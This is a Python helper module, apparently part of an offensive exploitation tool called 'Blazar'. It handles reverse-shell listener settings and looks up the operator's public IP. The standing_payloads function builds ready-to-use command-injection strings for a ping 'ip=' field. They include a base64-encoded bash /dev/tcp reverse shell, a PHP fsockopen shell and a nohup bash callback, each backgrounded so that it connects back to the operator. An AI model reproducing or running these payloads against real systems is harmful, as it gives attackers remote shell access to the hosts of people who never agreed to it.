"""R3 standing access — operator LHOST listener helpers.

Connect-back payloads fire *from the target* (CMDi/webshell). ALWAYS_BLOCK still
blocks local ``nc -e`` / ``/dev/tcp`` on the operator box. Attack modules that
need HttpSession stay in ``exploit_engine`` and import these helpers.
"""

from __future__ import annotations

import base64
import os
import re
import shlex
import socket
from urllib.request import Request, build_opener


def resolve_standing_listener() -> tuple[str, int] | None:
    """Operator reverse-shell listener from BLAZAR_LHOST / BLAZAR_LPORT.

    Rejects empty / loopback LHOST so we never aim standing shells at the
    operator box via localhost.
    """
    host = str(os.environ.get("BLAZAR_LHOST", "") or "").strip()
    port_raw = str(os.environ.get("BLAZAR_LPORT", "") or "4444").strip()
    if not host:
        return None
    low = host.lower()
    if low in {"127.0.0.1", "localhost", "::1", "0.0.0.0", "::"}:
        return None
    try:
        port = int(port_raw)
    except ValueError:
        return None
    if port < 1 or port > 65535:
        return None
    return host, port


def apply_standing_listener(host: str, port: int | str = 4444) -> tuple[str, int] | None:
    """Set BLAZAR_LHOST/LPORT in-process and return the resolved listener (or None)."""
    os.environ["BLAZAR_LHOST"] = str(host or "").strip()
    os.environ["BLAZAR_LPORT"] = str(port or "4444").strip() or "4444"
    return resolve_standing_listener()


def standing_listener_status() -> str:
    """Short operator-facing status for startup / preflight."""
    raw = str(os.environ.get("BLAZAR_LHOST", "") or "").strip()
    if not raw:
        return "unset"
    listener = resolve_standing_listener()
    if listener:
        return f"ready → {listener[0]}:{listener[1]}"
    return f"unusable ({raw!r} — loopback/empty/invalid; target cannot connect back here)"


def suggest_standing_lhost() -> str:
    """Best-effort public/egress IPv4 for the interactive LHOST prompt."""
    for url in (
        "https://ifconfig.me/ip",
        "https://api.ipify.org",
        "https://icanhazip.com",
    ):
        try:
            req = Request(url, headers={"User-Agent": "blazar-standing/1.0"})
            with build_opener().open(req, timeout=4.0) as resp:
                text = (resp.read() or b"").decode("utf-8", errors="replace").strip()
            if re.fullmatch(r"\d{1,3}(?:\.\d{1,3}){3}", text):
                return text
        except Exception:  # noqa: BLE001
            continue
    return ""


def local_ipv4s() -> set[str]:
    """Outbound / hostname IPv4s for reachability hints (not SCOPE)."""
    found: set[str] = set()
    try:
        hostname = socket.gethostname()
        for info in socket.getaddrinfo(hostname, None, socket.AF_INET):
            ip = info[4][0]
            if ip and not ip.startswith("127."):
                found.add(ip)
    except Exception:  # noqa: BLE001
        pass
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        probe.connect(("1.1.1.1", 80))
        found.add(probe.getsockname()[0])
        probe.close()
    except Exception:  # noqa: BLE001
        pass
    return found


def standing_payloads(lhost: str, lport: int) -> list[tuple[str, str]]:
    """CMDi ``ip=`` field values (ping prefix + payload). Prefer quote-safe forms."""
    try:
        from blazar_core.product_edition import is_recon_beta

        if is_recon_beta():
            return []
    except Exception:  # noqa: BLE001 — fail closed
        return []
    # Short ping (-c 1) so shell_exec returns faster; background the callback.
    bash_inner = f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"
    b64 = base64.b64encode(bash_inner.encode()).decode("ascii")
    php = (
        f"php -r '$s=@fsockopen(\"{lhost}\",{lport});"
        f"if($s){{$w=array(0=>$s,1=>$s,2=>$s);@proc_open(\"/bin/sh\",$w,$x);}}'"
    )
    return [
        (
            "bash_b64",
            f"127.0.0.1 -c 1; echo {b64}|base64 -d|bash >/dev/null 2>&1 &",
        ),
        (
            "php_fsock",
            f"127.0.0.1 -c 1; {php} >/dev/null 2>&1 &",
        ),
        (
            "bash_devtcp",
            (
                f"127.0.0.1 -c 1; nohup bash -c {shlex.quote(bash_inner)} "
                f">/dev/null 2>&1 &"
            ),
        ),
    ]


# Compat aliases used by exploit_engine internals
_local_ipv4s = local_ipv4s
_standing_payloads = standing_payloads
